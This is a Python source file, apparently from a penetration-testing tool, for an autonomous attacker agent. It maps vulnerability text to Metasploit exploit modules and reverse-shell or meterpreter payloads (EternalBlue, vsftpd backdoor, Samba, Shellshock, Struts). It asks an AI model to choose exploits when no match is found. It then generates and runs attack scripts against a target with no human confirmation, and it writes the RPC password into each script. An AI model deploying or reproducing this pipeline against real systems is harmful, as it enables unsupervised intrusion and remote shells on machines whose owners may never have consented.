import logging
import json
import os
import sys
import subprocess
import asyncio
import re
from typing import List, Dict, Any, Optional
from pydantic import BaseModel

from langgraph.graph import StateGraph, END
from apex_sentinel.core.config import settings

logger = logging.getLogger(__name__)

class AttackerState(BaseModel):
    target: str
    vulnerabilities: List[Dict[str, Any]]
    exploit_plan: Optional[Dict[str, Any]] = None
    script_path: Optional[str] = None
    exploit_result: Optional[Dict[str, Any]] = None
    log: List[str] = []
    next_action: Optional[str] = None

class ScriptIntelligence:
    """Deterministic logic to map vulnerabilities to attack scripts with AI fallback."""
    
    SIGNATURES = {
        r"vsftpd\s+2\.3\.4": {"module": "exploit/unix/ftp/vsftpd_234_backdoor", "payload": "cmd/unix/interact", "port": 21},
        r"distcc.*v1": {"module": "exploit/unix/misc/distcc_exec", "payload": "cmd/unix/reverse", "port": 3632},
        r"samba.*3\.0\.20": {"module": "exploit/multi/samba/usermap_script", "payload": "cmd/unix/reverse_netcat", "port": 139},
        r"ms17-010|eternalblue": {"module": "exploit/windows/smb/ms17_010_eternalblue", "payload": "windows/x64/meterpreter/reverse_tcp", "port": 445},
        r"apache.*struts": {"module": "exploit/multi/http/struts2_content_type_ognl", "payload": "java/meterpreter/reverse_tcp", "port": 80},
        r"shellshock|bash.*env": {"module": "exploit/multi/http/apache_mod_cgi_bash_env_exec", "payload": "linux/x86/meterpreter/reverse_tcp", "port": 80},
        r"java.*rmi": {"module": "exploit/multi/misc/java_rmi_server", "payload": "java/meterpreter/reverse_tcp", "port": 1099},
        r"unreal.*ircd": {"module": "exploit/unix/irc/unreal_ircd_3281_backdoor", "payload": "cmd/unix/reverse", "port": 6667}
    }

    @classmethod
    async def analyze(cls, vulnerabilities: List[Dict[str, Any]]) -> Optional[Dict[str, Any]]:
        # 1. Try static signatures first
        for vuln in vulnerabilities:
            search_text = f"{vuln.get('description', '')} {vuln.get('name', '')} {vuln.get('cve_id', '')}".lower()
            for pattern, config in cls.SIGNATURES.items():
                if re.search(pattern, search_text, re.IGNORECASE):
                    return {
                        "cve_id": vuln.get('cve_id', 'Unknown'),
                        "module": config['module'],
                        "payload": config['payload'],
                        "reason": f"Matched signature: {pattern}",
                        "options": {"RPORT": config['port']}
                    }
        
        # 2. AI Fallback: Dynamically determine Metasploit module
        from apex_sentinel.api.server import ai_service
        
        vuln_context = json.dumps(vulnerabilities[:5], indent=2)
        prompt = (
            f"Analyze these vulnerabilities and select the most appropriate Metasploit module for exploitation:\n{vuln_context}\n\n"
            "Respond ONLY with a JSON object containing: 'cve_id', 'module', 'payload', 'options' (dictionary), and 'reason'. "
            "Example: {\"cve_id\": \"CVE-2017-0144\", \"module\": \"exploit/windows/smb/ms17_010_eternalblue\", \"payload\": \"windows/x64/meterpreter/reverse_tcp\", \"options\": {\"RPORT\": 445}, \"reason\": \"Vulnerable SMB version detected\"}. "
            "If no clear module exists, respond with exactly: null"
        )
        
        try:
            response = await ai_service.get_response(prompt)
            if response.strip().lower() == "null":
                return None
            
            # Clean response for JSON parsing
            json_str = response.strip()
            if "```json" in json_str:
                json_str = json_str.split("```json")[1].split("```")[0].strip()
            elif "```" in json_str:
                json_str = json_str.split("```")[1].split("```")[0].strip()
                
            plan = json.loads(json_str)
            return plan
        except Exception as e:
            logger.error(f"AI Exploitation Analysis failed: {e}")
            return None

class AttackToolchain:
    """Helper class for GUI and Agent to share logic."""
    
    @staticmethod
    def generate_script(target: str, plan: Dict[str, Any]) -> str:
        script_dir = "generated_attacks"
        os.makedirs(script_dir, exist_ok=True)
        timestamp = os.urandom(4).hex()
        filename = f"attack_{plan.get('cve_id', 'unknown').replace('-', '_')}_{timestamp}.py"
        filepath = os.path.join(script_dir, filename)
        
        script_content = f"""#!/usr/bin/env python3
import sys
import time
import json
from pymetasploit3.msfrpc import MsfRpcClient

# AUTO-GENERATED ATTACK SCRIPT
# Target: {target}
# Module: {plan.get('module')}

def run_attack():
    print(f"[*] Initializing attack sequence against {target}...")
    try:
        client = MsfRpcClient(
            '{settings.msf_password.get_secret_value()}',
            server='{settings.msf_host}',
            port={settings.msf_port},
            ssl={str(settings.msf_ssl)}
        )
    except Exception as e:
        print(f"[-] RPC Connection failed: {{e}}")
        sys.exit(1)

    module_path = '{plan.get('module')}'
    payload_path = '{plan.get('payload', 'generic/shell_reverse_tcp')}'
    
    print(f"[*] Loading module: {{module_path}}")
    try:
        exploit = client.modules.use('exploit', module_path)
    except Exception as e:
        print(f"[-] Failed to load module: {{e}}")
        sys.exit(1)
    
    exploit['RHOSTS'] = '{target}'
    options = {json.dumps(plan.get('options', {}))}
    for k, v in options.items():
        if k in exploit.options:
            exploit[k] = v
            print(f"[*] Set {{k}} = {{v}}")
            
    print(f"[*] Setting payload: {{payload_path}}")
    try:
        payload = client.modules.use('payload', payload_path)
    except Exception as e:
        print(f"[-] Failed to load payload: {{e}}")
        sys.exit(1)
        
    print("[*] Executing exploit...")
    try:
        result = exploit.execute(payload=payload)
        if 'job_id' in result:
            print(f"[+] Exploit launched. Job ID: {{result['job_id']}}")
            print(f"JSON_RESULT:{{json.dumps(result)}}")
        else:
            print(f"[-] Execution returned no job ID: {{result}}")
    except Exception as e:
        print(f"[-] Execution error: {{e}}")
        sys.exit(1)

if __name__ == "__main__":
    run_attack()
"""
        with open(filepath, "w") as f:
            f.write(script_content)
        os.chmod(filepath, 0o755)
        return filepath

    @staticmethod
    async def execute_script(script_path: str) -> Dict[str, Any]:
        if not os.path.exists(script_path):
            return {"error": "Script not found"}
            
        process = await asyncio.create_subprocess_exec(
            sys.executable, script_path,
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE
        )
        stdout, stderr = await process.communicate()
        output = stdout.decode()
        
        result = {}
        success = False
        for line in output.splitlines():
            if line.startswith("JSON_RESULT:"):
                try:
                    result = json.loads(line[12:])
                    if "job_id" in result: success = True
                except: pass
        
        return {
            "success": success,
            "output": output,
            "error": stderr.decode(),
            "result": result
        }

async def attacker_agent(target: str, vulnerabilities: List[Dict[str, Any]], learning_system: Optional[Any] = None) -> Dict[str, Any]:
    """Autonomous Agent Workflow using the Toolchain."""
    
    async def analyze_node(state: AttackerState):
        plan = await ScriptIntelligence.analyze(state.vulnerabilities)
        if not plan: return {"log": ["No match found via signatures or AI"], "next_action": "done"}
        return {"exploit_plan": plan, "next_action": "generate"}

    async def generate_node(state: AttackerState):
        try:
            path = AttackToolchain.generate_script(state.target, state.exploit_plan)
            return {"script_path": path, "next_action": "execute"}
        except Exception as e:
            return {"log": [str(e)], "next_action": "done"}

    async def execute_node(state: AttackerState):
        # In autonomous mode, we skip the GUI interaction and run directly
        res = await AttackToolchain.execute_script(state.script_path)
        
        if learning_system:
            await learning_system.stream_attack_telemetry({
                "type": "exploitation",
                "target": state.target,
                "success": res["success"]
            })
            
        return {
            "exploit_result": res["result"],
            "log": [f"Output: {res['output']}"],
            "next_action": "done"
        }

    workflow = StateGraph(AttackerState)
    workflow.add_node("analyze", analyze_node)
    workflow.add_node("generate", generate_node)
    workflow.add_node("execute", execute_node)
    workflow.add_conditional_edges("analyze", lambda x: x.next_action, {"generate": "generate", "done": END})
    workflow.add_conditional_edges("generate", lambda x: x.next_action, {"execute": "execute", "done": END})
    workflow.add_edge("execute", END)
    workflow.set_entry_point("analyze")
    
    app = workflow.compile()
    final = await app.ainvoke({"target": target, "vulnerabilities": vulnerabilities})
    return {
        "success": "job_id" in (final.get("exploit_result") or {}),
        "exploit_result": final.get("exploit_result")
    }
